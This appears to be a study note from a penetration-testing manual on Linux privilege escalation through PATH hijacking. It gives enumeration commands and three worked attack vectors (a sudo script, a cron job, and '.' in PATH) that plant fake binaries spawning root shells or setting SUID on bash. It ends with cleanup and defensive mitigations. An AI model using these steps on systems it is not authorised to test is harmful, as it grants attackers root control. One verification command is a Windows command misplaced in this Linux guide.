# PATH Hijacking — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** A privileged script (sudo, cron, SUID) uses relative commands (e.g., `ls` instead of `/bin/ls`) and the current user can write to a directory that appears early in the `$PATH` environment variable.
>
> **FLOW:** ENUMERATE PATH → IDENTIFY WRITABLE DIR → FIND RELATIVE COMMANDS → HIJACK → EXECUTE → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `echo $PATH` → `sudo -l` → `cat /etc/crontab` → `ls -ld` on PATH directories
>
> **GOAL:** Execute arbitrary commands as a higher-privileged user by hijacking the execution of relative commands through directory precedence.

---

## 🎯 OBJECTIVE

Exploit the `$PATH` environment variable resolution to hijack command execution. When a privileged process executes a script containing relative commands, an attacker can place a malicious executable with the same name in a writable directory that appears earlier in the `$PATH`. This forces the system to execute the attacker's payload with elevated privileges instead of the legitimate system binary.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Check current PATH
echo $PATH
env | grep PATH

# Find writable directories in PATH
echo $PATH | tr ':' '\n' | xargs -I {} sh -c 'test -w "{}" && echo "Writable: {}"'

# Check for current directory (.) in PATH (Highly Dangerous)
echo $PATH | grep -qE "(^|:)\.(:|$)" && echo "[!] CURRENT DIRECTORY IN PATH!"
```

## Manual

### Script & Cron Analysis

```bash
# Check sudo permissions for scripts
sudo -l

# Read the allowed script and look for relative commands (lines not starting with /)
cat /path/to/allowed_script.sh | grep -E "^[a-zA-Z]"

# Check system cron jobs for relative commands
cat /etc/crontab
grep -r "^[^/]" /etc/cron.d/ /etc/cron.daily/ 2>/dev/null
```

### System-Wide PATH Settings

```bash
# Check global and user PATH configurations
cat /etc/environment
cat /etc/profile
cat /home/*/.bashrc | grep PATH
cat /home/*/.profile | grep PATH
```

> [!CHECK]  
> **High-Risk Indicators:**
> - **Writable PATH directories:** `/tmp`, `/dev/shm`, or misconfigured `/usr/local/bin`.
> - **Relative commands in scripts:** `ls`, `tar`, `cp`, `chmod`, `python` without absolute paths (e.g., `/bin/ls`).
> - **Current directory (`.`) in PATH:** Especially if it appears at the beginning (`PATH=.:$PATH`).
> 
> **Question:** Can I place a file in a writable PATH directory that matches a relative command used by a root script?

---

# 🧭 02 — DECISION TREE

```text
                     PATH ENUMERATION
                          │
                          ▼
                 Are there writable directories 
                 in the current $PATH?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Check privileged   Move to other 
              scripts (sudo,     vectors (SUID, 
              cron, SUID)        Cron injection)
                    │
                    ▼
              Do these scripts use 
              relative commands?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Create malicious   Move to other
              binary matching    vectors
              the command name
                    │
                    ▼
              Prepend writable dir 
              to PATH (if needed)
                    │
                    ▼
              Execute privileged 
              script / Wait for cron
                    │
                    ▼
                  ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Sudo Script with Relative Commands

> [!WHEN]  
> `sudo -l` reveals a script you can execute as root, and the script contains relative commands.

### CHECK

```bash
sudo -l
# Example output: (root) NOPASSWD: /usr/local/bin/backup.sh

cat /usr/local/bin/backup.sh
# Look for relative commands like: tar czf backup.tar.gz *
```

### EXPLOIT

```bash
# 1. Identify the relative command (e.g., 'tar')
# 2. Create a malicious payload in a writable PATH directory (e.g., /tmp)
echo '#!/bin/bash' > /tmp/tar
echo '/bin/bash -p' >> /tmp/tar   # Spawns a root shell
chmod +x /tmp/tar

# 3. Prepend the writable directory to your PATH
export PATH=/tmp:$PATH

# 4. Execute the vulnerable sudo script
sudo /usr/local/bin/backup.sh
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

### NEXT

```text
Root shell obtained?
 ├── YES → Collect proof → Cleanup
 └── NO  → Check if the script uses a different relative command
```

---

## Attack Vector 2 — Cronjob PATH Manipulation

> [!WHEN]  
> A root cronjob executes a script that uses relative commands, and the cron's default PATH includes a directory writable by the current user.

### CHECK

```bash
# Check cron PATH (usually defined at the top of /etc/crontab)
cat /etc/crontab | grep PATH
# Default is often: PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# Check if any of these are writable, or if a custom PATH is set
ls -ld /usr/local/bin /tmp /dev/shm
```

### EXPLOIT

```bash
# 1. Identify the relative command in the cron script (e.g., 'cp')
# 2. Create a malicious payload in a writable directory within the cron's PATH
echo '#!/bin/bash' > /usr/local/bin/cp
echo 'chmod +s /bin/bash' >> /usr/local/bin/cp
chmod +x /usr/local/bin/cp

# 3. Wait for the cronjob to execute (check /etc/crontab for timing)
# 4. Once executed, trigger the SUID bash
/bin/bash -p
```

### VERIFY

```bash
ls -la /bin/bash
id
```

---

## Attack Vector 3 — Current Directory (`.`) Injection

> [!WHEN]  
> The `$PATH` variable explicitly includes `.` (current directory), often due to poor system administration or a specific application setup.

### CHECK

```bash
echo $PATH | grep -E "(^|:)\.(:|$)"
```

### EXPLOIT

```bash
# 1. Navigate to a directory where you have write access
cd /tmp

# 2. Create a malicious script named after a common command
echo '#!/bin/bash' > ls
echo '/bin/bash -p' >> ls
chmod +x ls

# 3. If a privileged user or script runs 'ls' in this directory, 
#    or if you can trigger it via a vulnerable sudo script that 'cd's here:
./vulnerable_script.sh
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
whoami /groups
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0) or the target privileged user.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove malicious binaries and restore the environment to prevent persistent, noisy, or unintended executions.

### Remove Malicious Binaries

```bash
# Remove the hijacked commands
rm -f /tmp/tar /tmp/cp /tmp/ls
rm -f /usr/local/bin/cp
```

### Restore PATH (if modified globally, though usually session-based)

```bash
# Reset to a safe default
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PATH HIJACKING
│
├── Writable directory in $PATH?
│      └── YES → Check privileged scripts (sudo/cron/SUID)
│
├── Script uses relative commands (no leading '/')?
│      └── YES → Create malicious binary with the same name
│
├── Prepend writable dir to PATH?
│      └── YES → export PATH=/writable/dir:$PATH
│
├── Execute privileged script / Wait for cron?
│      └── YES → Payload executes with elevated privileges
│
└── Root shell obtained?
       └── YES → Verify → Clean up malicious binaries
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check current PATH|`echo $PATH`|
|Find writable PATH dirs|`echo $PATH \| tr ':' '\n' \| xargs -I {} sh -c 'test -w "{}" && echo "Writable: {}"'`|
|Check for `.` in PATH|`echo $PATH \| grep -qE "(^|:)\.(:|$)" && echo "DANGER"`|
|Find relative commands in script|`grep -E "^[a-zA-Z]" /path/to/script.sh`|
|Create malicious binary|`echo '#!/bin/bash' > /tmp/cmd; echo '/bin/bash -p' >> /tmp/cmd; chmod +x /tmp/cmd`|
|Hijack PATH|`export PATH=/tmp:$PATH`|
|Test SUID bash|`/bin/bash -p`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Writable PATH Dirs|FIM alerts on `/tmp` or `/usr/local/bin` executable creation|Restrict write permissions; mount `/tmp` as `noexec`|
|Relative Commands in Scripts|Static Application Security Testing (SAST) or grep audits|**Always use absolute paths** in scripts (e.g., `/bin/ls`)|
|Current Directory in PATH|Audit of `/etc/environment`, `/etc/profile`, and user dotfiles|Never include `.` in `$PATH`; sanitize environment variables|
|Sudo Script Abuse|Audit logs showing unexpected child processes spawned by sudo scripts|Restrict sudo to specific commands with absolute paths; avoid shell scripts|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the script exists."**
> 
> The vulnerability is **the reliance on relative command execution within a privileged context, combined with an environment where an attacker can control the resolution of those commands via the `$PATH` variable.**

> [!TLDR]  
> **1. Find writable PATH directory → 2. Find root script using relative commands → 3. Create malicious binary with matching name → 4. Hijack PATH → 5. Execute script → 6. Verify root → 7. Delete malicious binary.**

> [!WARNING]  
> **Always use absolute paths in your own scripts.** If you are writing a script that will be run with elevated privileges, never rely on `$PATH`. Always specify the full path (e.g., `/bin/tar`, `/usr/bin/id`) to prevent your own code from becoming a privilege escalation vector.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

